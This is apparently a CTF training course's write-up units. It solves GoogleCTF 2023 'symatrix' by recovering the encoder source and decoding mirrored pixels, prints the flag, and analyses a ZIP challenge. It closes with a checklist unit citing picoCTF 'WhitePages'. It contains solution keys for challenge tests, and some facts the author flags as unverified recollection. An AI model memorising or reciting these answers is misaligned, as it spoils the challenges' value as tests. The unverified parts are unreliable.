| Archive commit I used | `5bc289a4df13` |

**Environment.** Everything below was run on Ubuntu 24.04.5 LTS (Debian family) with Python 3.13.18, Pillow 13.0.0, NumPy 2.5.3 and git 2.43.0. I did not re-run it on Kali. On Debian or Kali, `apt install git python3-pil python3-numpy` gives the same tools at different versions. Everything is free and open source, and no hardware is needed.

**Timebox for a novice: 45 minutes total.** Triage takes 5, hypotheses and ranking 5, the first experiment 5, reading the mechanism 10, confirming 5, decoding 5 and the baseline check 10.

**Stop and re-triage if** you spend more than 10 minutes without killing or confirming a single hypothesis, if you hit your second dead end, or if a result is not one you predicted.

---

> [!question] Entry Prediction  
> The README says "reverse the encoder." `encoder.c` has 6,809 lines. The PNG is 1546 × 1020. Name the first move you would make, and one thing you expect to go wrong with it. Think about what your RE triage habit from CTF08 would do here.

> [!check]- Answer & Why  
> The habit is to treat a big C file as a binary-style reverse-engineering job: compile it, open it in a disassembler, read the generated code. That job costs an hour or more, and the line count is a clue that it is the wrong job. The first line of the file reads `/* Generated by Cython 0.29.33 */`. Cython is a tool that translates Python-like source into C so it can be compiled as a fast extension. Generated C is machine output, and nobody reads it for logic. The better question is which *representation* the real logic lives in, and a one-minute check answers it (below). The second likely failure is the stego reflex: run a least-significant-bit extractor on the PNG. That only tests one *encoding*, and the artifact does not use it.

---

### Conceptual Why + Worked Example

**Why the checklist transfers.** A category such as "jail", "esolang" or "stego" is only a common bundle of answers to the five dimension questions. A new artifact has answers too, just in an unfamiliar bundle. So you ask the questions directly.

| Dimension | Question | Answer for symatrix |
| --- | --- | --- |
| Representation | What form is the artifact literally in? | A PNG pixel grid. `encoder.c` is Cython output wrapping Python. |
| Encoding | How is the secret mapped into that form? | Unknown until we find the encoder's logic. |
| State | Does anything persist or vary across steps or runs? | The README implies a program with a random element, so possibly. |
| Timing | Does *when* anything happens matter? | No. Both artifacts are static files, so this is eliminated at zero cost. |
| Semantics | What does a structure mean to its consumer? | Unknown. What does a pixel pair mean? |

**Step 1: triage (artifact triage checklist, 2 minutes).** Trigger: any new files get the same four questions: what are they, how big, what do the first bytes say, and what is the container structure.

```bash
# env: Ubuntu 24.04.5 (Debian family) · file 5.45 (stock) · git 2.43.0 · Python 3.13.18
git clone --depth 1 --filter=blob:none --sparse https://github.com/sajjadium/ctf-archives.git
cd ctf-archives && git sparse-checkout set ctfs/GoogleCTF/2023/misc/symatrix
cd ctfs/GoogleCTF/2023/misc/symatrix
file symatrix.png; head -1 encoder.c; wc -l encoder.c; grep -c '"encoder.py"' encoder.c
```

Observed output (the clone progress line is trimmed):

```text
symatrix.png: PNG image data, 1546 x 1020, 8-bit/color RGB, non-interlaced
/* Generated by Cython 0.29.33 */
6809 encoder.c
72
```

The width of 1546 is exactly 2 × 773, so the image is suspiciously twice as wide as a typical photo of that height. The string `"encoder.py"` appears 72 times in generated C, which suggests the original source file name is embedded.

Keep the scripts in a *different* directory from the downloaded files and run them with `python3 -I` (isolated mode), so nothing in the untrusted directory can be imported by accident.

The container check is a second small script, `chunks.py`:

```python
# env: Ubuntu 24.04.5 · Python 3.13.18 (stdlib only)
import struct, sys
d = open(sys.argv[1], "rb").read()
print("magic:", d[:8]); o = 8
while o < len(d):
    n, = struct.unpack(">I", d[o:o+4]); t = d[o+4:o+8].decode()
    print(f"chunk {t} len={n}"); o += 12 + n
    if t == "IEND": break
print("bytes after IEND:", len(d) - o)
```

Observed output of `python3 -I chunks.py symatrix.png`:

```text
magic: b'\x89PNG\r\n\x1a\n'
chunk IHDR len=13
chunk IDAT len=65536   (four of these, then one with len=2812)
chunk IEND len=0
bytes after IEND: 0
```

The container is clean: no extra chunks and no trailing data.

---

**Step 2: hypothesis set, then rank by elimination per minute.** *Elimination count* here means how many live hypotheses a result could kill. It is an informal stand-in for information gain.

| ID | Hypothesis | Dimension |
| --- | --- | --- |
| H1 | The payload is in the PNG container (extra chunks or trailing bytes) | Representation |
| H2 | Classic LSB plane embedding in the pixels | Encoding |
| H3 | The doubled width encodes a pairing: the right half relates to the left half | Representation + semantics |
| H4 | `encoder.c` is real compiled logic that must be reverse engineered | Representation |
| H5 | `encoder.c` is a transpile whose original Python survives in comments | Representation |

| Experiment | Cost (novice) | Can kill | Verdict |
| --- | --- | --- | --- |
| E1 chunk walk | 1 min | H1 | Already done in triage, and H1 is dead. |
| E2 LSB-plane extraction | 3 min | H2 | Low yield. It kills one hypothesis. |
| E3 mirror comparison | 3 min | H3 | Needs a predicted pattern first. |
| E4 compile and disassemble | 60+ min | H4 | Reject for now. |
| **E5 recover source from comments** | **1 min** | **H4 and H5 at once, and it reframes H2 and H3** | **Run it first.** |

E5 costs the same as E1 and kills more. It also hands you the encoder, which turns H2 and H3 into predictions you can check cheaply. That is the cheapest-first rule combined with the elimination count.

```mermaid
flowchart TD
  A["Artifacts: README, encoder.c, symatrix.png"] --> B["Triage: file, head, chunk walk"]
  B --> C{"Hypotheses H1 to H5"}
  C --> D["Rank by elimination per minute"]
  D --> E["E5: does encoder.c carry its Python source?"]
  E -->|"72 hits"| F["Read recovered encoder: mechanism known"]
  E -->|"0 hits"| I["Fall back: E2 and E3 on the PNG"]
  F --> G["E3: predict two delta vectors, then test"]
  G -->|"confirmed"| H["Decode, then baseline round trip"]
  G -->|"unexpected vectors"| J["Stop and re-triage"]
```

---

**Step 3: run E5.** Cython writes the original source lines into the C file as comments. Each comment block starts with the line number, shows a few lines of context, and marks the active line with `# <<<<<<<<<<<<<<`. The script rebuilds the source from those blocks.

```python
# env: Ubuntu 24.04.5 · Python 3.13.18 (stdlib only)   usage: python3 -I recover_src.py encoder.c
import re, sys
MARK = "# <<<<<<<<<<<<<<"
src = open(sys.argv[1], encoding="utf-8", errors="replace").read().split("\n")
lines, marked, i = {}, set(), 0
while i < len(src):
    m = re.match(r'\s*/\* "encoder\.py":(\d+)\s*$', src[i])   # header = line number of the marked line
    if m:
        n, body, j = int(m.group(1)), [], i + 1
        while not src[j].strip().startswith("*/"):
            body.append(src[j][3:] if src[j].startswith(" * ") else src[j][2:]); j += 1
        k = next((x for x, t in enumerate(body) if MARK in t), None)
        for x, t in enumerate(body if k is not None else []):
            ln, t = n - k + x, t.replace(" " * 13 + MARK, "").rstrip()
            if ln not in marked: lines[ln] = t        # a marked line always wins over context copies
            if x == k: marked.add(ln)
        i = j
    i += 1
for ln in sorted(lines): print(f"{ln:3d}: {lines[ln]}")
```

Observed: 68 lines of Python (blank lines trimmed below).

```text
  5: def hexstr_to_binstr(hexstr):      16: def pixel_bit(b):
  6:     n = int(hexstr, 16)            17:     return tuple((0, 1, b))
  ...                                   20: def embed(t1, t2):
 11:     if len(bstr) % 8 != 0:         21:     return tuple((t1[0]+t2[0], t1[1]+t2[1], t1[2]+t2[2]))
 12:         bstr = '0' + bstr          24: def full_pixel(pixel):
 13:     return bstr                    25:     return pixel[1] == 255 or pixel[2] == 255
 30: data_to_hide = binascii.hexlify(bin_data).decode('utf-8')
 35: nx_len = x_len * 2                 45: nx_len = nx_len - 1
 51:         pixel = new_matrix[j, i] = base_matrix[j, i]
 53:         if remaining_bits > 0 and next_position <= 0 and not full_pixel(pixel):
 54:             new_matrix[nx_len - j, i] = embed(pixel_bit(int(binary_string[0])),pixel)
 55:             next_position = randint(1, 17)
 56:             binary_string = binary_string[1:]
 57:             remaining_bits -= 1
 58:         else:
 59:             new_matrix[nx_len - j, i] = pixel
 60:             next_position -= 1
```

Dead end accounting so far: 0 of 2 used. H4 is dead, because the logic is in plain sight.

---

**Step 4: read the mechanism, one causal step at a time.**

| Lines | What happens | Consequence for a decoder |
| --- | --- | --- |
| 51 | Each original pixel is copied unchanged into the left half. | The left half is a clean reference. |
| 54, 59 | The same pixel goes to the mirror position `nx_len - j` in the right half. It is either copied verbatim (59) or *embedded* (54). | The right half is a copy that is sometimes altered. |
| 17, 21 | Embedding adds `(0, 1, b)`: green plus 1 always, blue plus the payload bit. | A mismatching pair has delta `(0, 1, b)`. The blue delta *is* the bit. |
| 25 | Pixels with green or blue equal to 255 are never embedded. | No overflow, so no confusing wrap-around deltas. |
| 53, 55 | Embed only when bits remain and a countdown is at or below zero. The countdown is reset to a random 1 to 17. | Positions are random, but the mismatch itself marks every carrier. |
| 30, 6 | Flag bytes become a hex string, then an integer, then bits. | `int(hexlify(x), 16)` is just the integer value of the bytes. The bits are the flag's own bits. |

**Decision.** Rejected: "recover the random generator's seed to find positions." Reason: the mismatch already flags every carrier, so the randomness never needs to be reproduced. This is the state dimension answered: the randomness is *non-determinism*, not hidden state the decoder must know.

**Step 5: confirm with a prediction before decoding (E3).** The code predicts exactly two kinds of mismatch, `(0,1,0)` and `(0,1,1)`. Anything else means the model is wrong, and that would be a re-triage trigger. One script does both the check and the decode:

```python
# env: Ubuntu 24.04.5 · Python 3.13.18 · Pillow 13.0.0   usage: python3 -I symatrix_decode.py symatrix.png
import sys
from PIL import Image
im = Image.open(sys.argv[1]).convert("RGB"); W, H = im.size; px = im.load()
bits, vectors = "", {}
for i in range(H):                               # same scan order as the encoder: rows, then columns
    for j in range(W // 2):
        L, R = px[j, i], px[W - 1 - j, i]        # original pixel vs its mirror in the right half
        if L != R:
            v = tuple(R[c] - L[c] for c in range(3)); vectors[v] = vectors.get(v, 0) + 1
            bits += str(R[2] - L[2])             # blue-channel delta is the payload bit
print("size", W, "x", H, "| mismatching pairs:", len(bits), "| delta vectors:", vectors)
print(int(bits, 2).to_bytes(len(bits) // 8, "big"))
```

Observed:

```text
size 1546 x 1020 | mismatching pairs: 272 | delta vectors: {(0, 1, 0): 135, (0, 1, 1): 137}
b'CTF{W4ke_Up_Ne0+Th1s_I5_Th3_Fl4g!}'
```

Only 272 of 788,460 pairs differ, and exactly two delta vectors appear. 272 bits is 34 bytes, which matches the length of the decoded flag. The prediction held.

**Step 6: known-good baseline (10 minutes, optional but recommended).** Rebuild the encoder from the recovered lines. Run it twice on your own synthetic image and flag, then check that your decoder recovers what you hid.

```bash
# env: Ubuntu 24.04.5 · Python 3.13.18 · Pillow 13.0.0 · scripts from Steps 3 and 5 in the parent directory
mkdir lab && python3 -I recover_src.py /path/to/encoder.c | python3 -I -c "
import re, sys
L = {int(m[1]): m[2] for m in (re.match(r'\s*(\d+): (.*)', l.rstrip('\n')) for l in sys.stdin)}
print('\n'.join(L.get(n, '') for n in range(1, max(L) + 1)))" > lab/encoder_recovered.py
python3 -I -c "
import random
from PIL import Image
random.seed(7)
im = Image.new('RGB', (64, 48))
im.putdata([(random.randint(0, 200), random.randint(0, 200), random.randint(0, 200)) for _ in range(64 * 48)])
im.save('lab/original.png')"
printf 'CTF{lab_only_roundtrip}' > lab/flag.txt
cd lab
for k in 1 2; do python3 -I encoder_recovered.py > /dev/null; echo "run $k: exit=$? sha=$(sha256sum symatrix.png | cut -c1-12)"; python3 -I ../symatrix_decode.py symatrix.png; done
```

Observed:

```text
run 1: exit=1 sha=b76233cd78bf
size 128 x 48 | mismatching pairs: 184 | delta vectors: {(0, 1, 0): 83, (0, 1, 1): 101}
b'CTF{lab_only_roundtrip}'
run 2: exit=1 sha=d7bf9684c1e4
size 128 x 48 | mismatching pairs: 184 | delta vectors: {(0, 1, 0): 83, (0, 1, 1): 101}
b'CTF{lab_only_roundtrip}'
```

(`exit=1` is not an error. Line 68 of the original script calls `exit(1)` at the end.)

---

### Faded Example

You just watched the state dimension get resolved with a baseline. Here is the same move on a fresh question, with your part left blank. Use the two observed runs above.

**Given (steps 1 and 2 done).** You rebuilt the encoder and ran it twice on identical inputs. Output files differ between runs (`sha=b76233cd78bf` and `sha=d7bf9684c1e4`). Both decode to the same string, and both show 184 mismatches with vector counts 83 and 101.

**Your steps.**

1. In the decode rule `bits += str(R[__] - L[__])`, fill in the channel index.
2. Say what the *differing hashes* prove about the state dimension.
3. Say what the *identical vector counts* prove, and which fact about the payload explains them.
4. State what you would conclude, and what you would do next, if the two runs had decoded to *different* strings.

> [!question] Faded step check  
> Fill in steps 1 to 4 before opening the answer.

> [!check]- Answer & Why
>
> 1. **Index 2 (blue).** The green delta is always 1 and the red delta is always 0, so those channels carry no information. Only blue varies with the payload bit.
> 2. **The encoder is non-deterministic.** Same inputs gave different outputs, which matches the `randint(1, 17)` gap at line 55. This is randomness inside the encoder, not hidden state the decoder must reproduce.
> 3. **The payload bits are the same in both runs.** Embedded 0-bits and 1-bits are counted separately (83 and 101), and those counts depend only on the flag's bits, not on where they land. Identical counts and an identical decode show that randomness changed *positions only*.
> 4. **The decoder would be broken or the encoder model wrong.** Different decodes from identical inputs would mean positions matter to the payload (for example, bit order depending on gap size). The next step would be to re-read lines 53 to 60, since the mismatch-only rule would be wrong. That is a re-triage trigger.

---

### Boundary Conditions & Failure Modes

**The wrong hypothesis, and what killed it.** The reflex hypothesis is *H2: this is classic LSB stego.* LSB means the least-significant bit of each color value. I ran the standard test *after* solving, to price what the reflex would have cost:

```python
# env: Ubuntu 24.04.5 · Python 3.13.18 · Pillow 13.0.0 · NumPy 2.5.3   usage: python3 -I lsb_reflex.py symatrix.png
import sys, numpy as np
from PIL import Image
a = np.asarray(Image.open(sys.argv[1]).convert("RGB")).reshape(-1, 3)
for name, ch in {"R": a[:,0], "G": a[:,1], "B": a[:,2], "RGB interleaved": a.reshape(-1)}.items():
    bits = (ch & 1).astype(np.uint8); bits = bits[: len(bits) // 8 * 8]
    for order in ("big", "little"):
        s = np.packbits(bits, bitorder=order).tobytes()
        print(f"{name:16s} {order:6s} printable={sum(32 <= c < 127 for c in s)/len(s):.2f} 'CTF{{' found={b'CTF{' in s}")
```

Observed:

```text
R                big    printable=0.00 'CTF{' found=False
R                little printable=0.00 'CTF{' found=False
G                big    printable=0.06 'CTF{' found=False
G                little printable=0.06 'CTF{' found=False
B                big    printable=0.00 'CTF{' found=False
B                little printable=0.00 'CTF{' found=False
RGB interleaved  big    printable=0.04 'CTF{' found=False
RGB interleaved  little printable=0.05 'CTF{' found=False
```

All eight variants are null. That is dead end 1 *if you had taken this route*, and it would have cost about 3 to 10 minutes plus the temptation to try more variants. The real path spent 0 dead ends.

**The misconception it corrects.** Two beliefs fail together here. The first is "a novel artifact needs new course material." Nothing new was needed: the representation question (what *is* `encoder.c`?) was already on the checklist. The second is "a failed transfer means the framework is incomplete." The LSB failure came from choosing an *instance* (a specific encoding) before the representation was understood. The framework had the right dimension and the wrong priority.

**When this procedure breaks.**

| Failure mode | Evidence | Response |
| --- | --- | --- |
| Recovered source has holes | My first rebuild kept only lines marked `# <<<<<<<<<<<<<<` and dropped `else:` at line 58. The baseline run printed `bits: 10557` and raised `ValueError` instead of the flag. | Keep the context lines in each comment block (as `recover_src.py` does), and always run a baseline round trip before trusting a rebuilt program. |
| Comments are absent | Count of `"encoder.py"` matches would be 0. | Fall back to E2 and E3 on the PNG; the mirror test needs no source. |
| Capacity assumption fails | `len(bits)` not a multiple of 8. The encoder pads only one zero bit (lines 11 to 12). | A flag whose first byte has two or more leading zero bits would misalign; re-derive the padding. 272 bits did not hit this. |
| Static artifact turns out interactive | A service, not a file. | Re-open the timing and state dimensions. Here timing was eliminated only because the artifacts are static. |

**Stop and re-triage if** the delta vectors include anything other than `(0,1,0)` and `(0,1,1)`, or the recovered source has fewer than ~60 lines.

---

### Exit Check (Unassisted Problem & Transfer)

> [!question] Unassisted problem (same artifact)  
> Using only lines 53 to 60 of the recovered encoder and the fact that there were 272 payload bits, predict (a) the smallest and largest possible spacing between consecutive mismatching pixels, (b) roughly which rows of the 1020-row image hold all of the mismatches, given that each row has 773 left-half pixels. Then write the experiment that would verify your prediction, using the same pixel pairs as `symatrix_decode.py`.

> [!check]- Answer & Why  
> **(a)** After an embed, `next_position` becomes some `g` from 1 to 17. Each later pixel hits the `else` branch and decrements it, so the next embed happens at the pixel where the counter has reached 0. That is `g + 1` pixels later, so the spacing ranges from **2 to 18** and averages about 10. **(b)** 272 bits × about 10 pixels is about 2,720 pixels, and 2,720 / 773 is about 3.5 rows. So all mismatches should sit in roughly **rows 0 to 3**, and the encoder stops embedding once the bits run out.
>
> Verification script, run in the same directory as the PNG:
>
> 
>
```python
# env: Ubuntu 24.04.5 · Python 3.13.18 · Pillow 13.0.0
from PIL import Image
im = Image.open("symatrix.png").convert("RGB"); W, H = im.size; px = im.load()
pos = [(i, j) for i in range(H) for j in range(W // 2) if px[j, i] != px[W-1-j, i]]
flat = [i * (W // 2) + j for i, j in pos]
gaps = [b - a for a, b in zip(flat, flat[1:])]
print("rows", sorted({i for i, j in pos}), "gap min/max/mean", min(gaps), max(gaps), round(sum(gaps)/len(gaps), 2))
```
>
> Observed: rows `[0, 1, 2, 3]`, gaps min 2, max 18, mean 9.8. A model of the code, not a lookup of the answer, predicted all three numbers.

> [!question] Transfer case (a different real artifact, unaided)  
> A second retired challenge: GoogleCTF 2022, misc, "APPNOTE.TXT", file `dump.zip`, from the same archive. Facts I measured, with these commands:
>
> `file dump.zip` says: Zip archive data, at least v0.0 to extract, compression method=store. The file is **61,594 bytes**.  
> `unzip -l dump.zip` (UnZip 6.00) lists **one** entry, `hello.txt`, 41 bytes. Python's `zipfile.ZipFile(...).namelist()` also returns **one** entry.  
> Scanning the raw bytes for ZIP record signatures finds **686** local headers (`PK\x03\x04`), **686** central-directory headers (`PK\x01\x02`) and **21** end-of-central-directory records (`PK\x05\x06`).  
> The content of `hello.txt` is the 41-byte string "There's more to it than meets the eye...".
>
> (1) Which dimension does the surprise sit on? (2) Write three structural hypotheses. (3) Pick the cheapest experiment that discriminates among them and say what each outcome would mean. (4) Give your timebox and a stop condition. You do not have to solve the challenge.

> [!check]- Answer & Why  
> **(1) Representation.** A tiny listed payload inside a file about 1,500 times larger, plus a signature count that disagrees with what two independent parsers report, is a mismatch between the container's *structure* and its *interpretation*. Timing is eliminated (static file). Semantics is secondary: what the length and count fields mean to a parser.
>
> **(2) Hypotheses.** H-A: the extra headers are inert padding or decoy bulk. H-B: the file contains several overlapping or nested ZIP structures, and parsers choose among them by rules such as "trust the last end record." H-C: the other records are real entries, and the count or offset fields in the terminating record tell parsers to ignore them.
>
> **(3) Cheapest experiment.** Print the fields of all 21 end-of-central-directory records: entry count, central-directory size, central-directory offset, comment length. That is a few lines of `struct.unpack`, about 5 minutes and no new tools. I ran it. Observed: every record claims **entries = 1**. Offsets and sizes vary. Comment lengths fall by 22 from record to record (440, 418, 396, ... down to 0). The *last* record, at byte 61,572, has `cd_offset = 80` and `cd_size = 61,492`, which is about 685 entries' worth of headers.
>
> **What the outcomes mean.** All-equal sizes would favor H-A. Different offsets and sizes with a shared count favor H-B or H-C. The observed pattern says the **count field and the size field disagree**: one entry is declared, but 61,492 bytes of central directory follow. That leans toward H-C [Inference], and the nested comment lengths suggest records stacked inside each other's comments [Inference].
>
> **Next, untested here.** Walk the central directory by *size* rather than by *count*, and list every header. I stopped before running it, so do not treat the rest of the challenge as solved here.
>
> **(4) Timebox and stop.** 30 minutes for a novice. Stop and re-triage if the second dead end comes before any field disagreement is found, or if a parser that ignores counts also shows only one entry. Two dead ends is the abandonment limit.

---

### Retention Anchors

**Decision triggers (recognition before recall).**

- Header says `Generated by ...` or the file is huge and regular → check whether the *source* survives inside it before analyzing the output.
- An image's width or height is exactly 2× or ½ of a normal size → test for a pairing (mirror, split, interleave) before testing for noise-level hiding.
- A parser's count disagrees with a raw signature count → the container's own length fields are the artifact.
- Everything is a static file → timing is eliminated; say so and move on.

**Invariants.**

- Rank experiments by elimination per minute, not by familiarity.
- Predict the *form* of the result before running a confirming test, and re-triage if the form is wrong.
- Never trust a rebuilt program until a baseline round trip passes.
- A null result kills an *instance*, not a *dimension*.

**Common error traps.**

| Trap | Why it fails |
| --- | --- |
| Treating generated C as an RE target | The real logic is one `grep` away in the comments, so the cost is wasted. |
| Chasing the random generator's seed | The mismatch already flags every carrier. |
| "Nothing taught matches, so I'm stuck" | The five dimensions apply to any artifact; the categories were never the point. |
| Trusting recovered code with missing `else:` lines | It silently changes control flow; the baseline run exposed it. |

The next unit (ch06.it03) is the capstone retrospective.

## Capstone Retrospective: Building a Personal Dimension Checklist

## Capstone Retrospective: Building a Personal Dimension Checklist

### Advance Organizer

**Where this fits.** This is the last unit. In the previous unit (*Novel Transfer Challenge: An Artifact Outside Every Taught Example*), you faced a challenge matching no category you had studied and ran the full hypothesis cycle without help. This unit turns that skill into a tool you own.

**The problem it solves.** On finals day, nobody hands you the course's wording. You have a cold artifact and a clock. A checklist you memorized as words tends to disappear under pressure. One you built in your own terms, and tested against a real case, survives.

**What you will produce (two new ideas):**

- **Personal checklist synthesis:** compressing the five-dimension hypothesis checklist and the cheapest-experiment rule into a short page in your own words.
- **Procedure self-audit:** using that page to explain each dead end you hit during the course, by naming which step of the procedure failed.

**Authorization note.** Everything here runs on a lab machine you own, against retired, publicly archived challenges.

**Timebox for a novice:** 90 minutes total.

- 15 min reading
- 30 min re-deriving the worked case
- 30 min writing your checklist
- 15 min on the dead-end audit

**Stop and re-triage if:** you have spent 20 minutes on the worked case without a decoded result. Skip to the audit using dead ends from your own notes.

### Entry Prediction

> [!question] Entry Prediction  
> You have a one-page checklist the course gave you. You reread it twice the night before the finals. Do you now "have" the skill? Commit to a yes/no and one reason before opening the answer.

> [!check]- Answer & Why  
> **No.** Recognizing the words on a page (recognition) is a different act from producing a hypothesis list from a blank artifact (recall under pressure). Rereading trains the first. Only re-deriving a case, where you generate the hypotheses yourself, trains the second. That is why this unit makes you re-derive before you write.

### Intuition to Formalism (Concreteness Fading)

#### Concrete: a file that looks empty

The case is **picoCTF 2019 "WhitePages"** (retired; archived in the picoCTF practice area). The challenge gives a text file that appears blank. Details below come from public writeups and recollection. **[Unverified]**: confirm each against your own download.

You open it and see nothing. A beginner concludes "nothing is there." An operator concludes "something renders as nothing," so the next question is *what could render as nothing?*

#### Representational: the dimension table

Each dimension asks one question of the artifact and points to one cheap signal.

| Dimension | The question it asks | Cheap signal to look at |
| --- | --- | --- |
| Representation | What symbols is the data physically made of? | `file`, hexdump, character histogram |
| Encoding | What transformation turns symbols into meaning? | Charset, alphabet size, length divisibility |
| State | Does the target remember anything between inputs? | Does it respond differently on repeat? (needs a live target) |
| Timing | Does response *time* carry information? | Repeated trials, averaged |
| Semantics | Is the input treated as code or as a rule to apply? | Syntax fingerprint, restricted-alphabet cue |

Rows 3 and 4 need a running target. A static file has no state or timing, so those two rows are **eliminated for free** by the artifact's nature.

#### Abstract: the invariant

> **Generate at least one hypothesis per dimension. Then run the experiment with the most eliminations per minute.**
>
> $$
> \text{priority} = \frac{\text{hypotheses an outcome would eliminate}}{\text{minutes the experiment costs}}
> $$

This is informal. You are comparing, not computing.

### Worked Example: Re-deriving "WhitePages" Step by Step

**Environment (all tools free, no licensed software):** Debian 12 "bookworm" or Kali rolling. Packages: `file`, `xxd`, `binutils`, `python3`. I did **not** run these commands during authoring, so no output is shown. Your own recorded output is the evidence. Record versions with:

```bash
# Base image: Debian 12 (bookworm) or Kali rolling
apt-cache policy file xxd binutils python3
# Observed output: <paste yours here>
```

**Step 1: Triage the artifact before theorizing.** Run `file whitepages.txt` and `xxd whitepages.txt | head`. *Decision:* artifact-first triage is the cheapest move, costing seconds. It also kills the state and timing rows at once, since a file cannot respond.

**Step 2: Write the hypothesis set, one per live dimension.**

- *Representation:* characters that look identical on screen but differ in bytes.
- *Encoding:* two such characters stand for bits, which decode to ASCII.
- *Semantics:* the file is a program in an esoteric whitespace-only language.

**Step 3: Pick the cheapest discriminating experiment.** A character histogram, about 30 seconds, separates all three hypotheses:

```python
# Base image: Debian 12 | python3 (bookworm default; record yours with python3 --version)
import sys
from collections import Counter
text = open(sys.argv[1], encoding="utf-8", errors="replace").read()
for ch, n in Counter(text).most_common():
    print(f"U+{ord(ch):04X}  count={n}")
# Observed output: <paste yours here>
```

Run it as `python3 hist.py whitepages.txt`.

**Predictions, not observations** (compare yours against them):

- Exactly two distinct symbols → the encoding hypothesis survives.
- A space, a tab, and a linefeed all present → the semantics hypothesis (the Whitespace language) comes alive.

Writeups I recall describe the two symbols as an ordinary space and a wider Unicode space. **[Unverified]**: your histogram decides.

### First-Principles Mechanism & Misconceptions

```mermaid
flowchart TD
  A[Cold artifact] --> B[Triage: file, hexdump, histogram]
  B --> C[One hypothesis per dimension]
  C --> D[Rank experiments: eliminations per minute]
  D --> E[Run cheapest one inside its timebox]
  E --> F{Hypothesis killed or confirmed?}
  F -- confirmed --> G[Decode or exploit, then verify]
  F -- killed --> H[Record dead end]
  H --> I{Two dead ends?}
  I -- no --> D
  I -- yes --> J[Re-triage from the artifact]
  J --> B
```

**Why the cycle works.** Each experiment is a question whose answer removes some hypotheses. Cheap experiments that remove many hypotheses shrink the search fastest. The two-dead-end rule exists because a third failure on the same framing usually means your *hypothesis set* is wrong, not your execution.

**The failed path (name it, kill it).**

- **Wrong hypothesis:** "It's an esoteric Whitespace program." It is tempting because "blank-looking file" triggers the syntax-as-fingerprint reflex.
- **Evidence that kills it:** the histogram. Two distinct symbols and no tab or linefeed structure mean the language's instruction set has nothing to work with. **[Inference]**, because a two-symbol file cannot express that language's instructions in any meaningful way.
- **Misconception corrected:** *blank-looking ≠ esoteric language.* A fingerprint needs the *right alphabet*, not just an unusual one.

#### Misconception 1: "The checklist must be reproduced verbatim."

> [!question] Predict → Refute → Repair  
> **Predict:** Two students face a novel artifact. One recites the course's five-dimension wording perfectly. The other wrote his own four-word-per-dimension version and used it on a real case. Who generates a *new* hypothesis faster? Commit, then open the answer.

> [!check]- Answer & Why  
> The second student, usually. **Refute:** verbatim wording is only a retrieval cue, and it fails when the artifact doesn't resemble the examples that anchored it. **Repair:** your words encode *your* examples and *your* mistakes, so they trigger on novel artifacts. Fidelity to the course's text is not the goal. Fidelity to the five *questions* is.

#### Misconception 2: "Reviewing counts as refreshing."

> [!question] Predict → Refute → Repair  
> **Predict:** You skim all 23 earlier units for an hour. Is that equivalent to the 30-minute re-derivation above? Commit, then open the answer.

> [!check]- Answer & Why  
> No. **Refute:** skimming shows you answers already known, so it feels fluent without testing whether you could produce them. **Repair:** re-derive one case from the artifact alone, writing the hypothesis set *before* looking at any notes. Fluency from rereading is the illusion the unaided transfer test was built to expose.

### Building Your Checklist

**Procedure (30 minutes).**

1. Close all notes. From memory, write one question per dimension.
2. Add one line: "cheapest experiment = most eliminations per minute."
3. Add one line: "two dead ends on a framing → re-triage from the artifact."
4. Open the course notes only now, and mark any dimension you forgot. That gap is your weakest row.

**One possible wording, shown only so you can see that wording is personal and not to be copied:**

> *What is it made of? How is meaning encoded? Does it remember? Does time leak? Is it code?* Pick the test that kills most per minute. Two misses → start over at the file.

**Stop and re-triage if** you cannot write a signal for a dimension within 5 minutes. Look for a real example from your own dead ends instead of inventing a signal.

#### Procedure self-audit

For each dead end you remember from the course, classify its *origin* in one of four ways:

| Origin | Meaning | Example symptom |
| --- | --- | --- |
| Dimension skipped | Never generated the hypothesis | The real answer lived in a row you never wrote |
| Bad ordering | Generated it, but ran an expensive test first | Forty minutes in before a 30-second histogram |
| Non-discriminating test | Both live hypotheses predicted the same result | The result "fit everything" |
| Timebox overrun | Right idea, no stop condition | Kept going past the point of re-triage |

Aim for **no more than two dead ends** per challenge. The audit shows which origin your own dead ends cluster in, and that becomes the one line you emphasize in your checklist.

### Contrasting Cases

|  | Case A: WhitePages | Case B: Based | Non-example: pasted checklist |
| --- | --- | --- | --- |
| Artifact | Static, apparently blank file | Interactive prompt that asks you to convert data between bases | Course text copied into your notes |
| Live dimensions | Representation, encoding | Encoding, a semantic transform, state (does the question change each round?) | None generated |
| First experiment | Character histogram | Answer one round, compare against the next | Reread |
| Failure mode it teaches | Esoteric-language misread | Interactive-prompt misread | Fluency illusion |
| Runnable? | Yes, with your download | **No command block.** The original server is likely offline **[Unverified]**; I will not invent its output | n/a |

Case B details (picoCTF 2019 "Based") come from recollection of the public archive. **[Unverified]**: verify against a writeup before relying on specifics.

**Reading across cases.** In A, the artifact had no interactivity, so two dimensions vanished immediately. In B, the prompt *looks* like a jail or a shell, but nothing restricts you. It is an encoding task wearing an interactive costume. The non-example differs in kind: it contains no hypotheses at all.

**Defensive signature.** Whitespace-variant hiding is detectable by counting Unicode "space separator" characters in text that claims to be plain. A defender can flag any document where several distinct space code points appear.

### Exit Check (Unassisted Production)

> [!question] Mechanism recall  
> From memory: name the five dimensions, and state the rule for choosing among experiments.

> [!check]- Answer & Why  
> Representation, encoding, state, timing, semantics. Choose the experiment with the most eliminations per minute of cost. Using your own phrasing is correct and expected. What must survive is the five questions and the ratio.

> [!question] Discrimination  
> A file's histogram shows exactly two distinct symbols. Which of these does it support, and why: (a) a Whitespace-language program, (b) a two-symbol bit encoding, (c) a timing channel?

> [!check]- Answer & Why  
> (b). Two symbols are enough for bits. (a) needs a richer alphabet **[Inference]**. (c) is impossible because a static file has no response time. Matching the alphabet size to the hypothesis is the core of the cheapest-experiment habit.

> [!question] Novel transfer  
> You are given an unfamiliar archived artifact. Write your first three actions, with the dimension each one probes and its timebox.

> [!check]- Answer & Why  
> A strong answer: (1) `file` plus hexdump, about 2 minutes, probes representation and kills inapplicable rows; (2) a symbol histogram, about 5 minutes, probes encoding and semantics; (3) a one-line hypothesis table with a stop condition ("two dead ends → re-triage"). Any answer that reads the artifact *before* theorizing and that states a stop rule earns the point.

> [!question] Spiral link: ranking (ch05.it01) and cold-artifact hypotheses (ch01.it04)  
> Which of your own past dead ends came from *bad ordering* rather than a *skipped dimension*, and how would the ratio rule have changed it?

> [!check]- Answer & Why  
> Your answer is personal. A good one names a specific dead end where a slow test ran before a fast one that would have killed the same hypotheses. The ratio rule would have reordered them. If you cannot name one, redo the audit table above, because that means the classification step was skipped.

### Retention Anchors

**Lean primitives**

- Five dimensions: representation, encoding, state, timing, semantics.
- Artifact first, theory second.
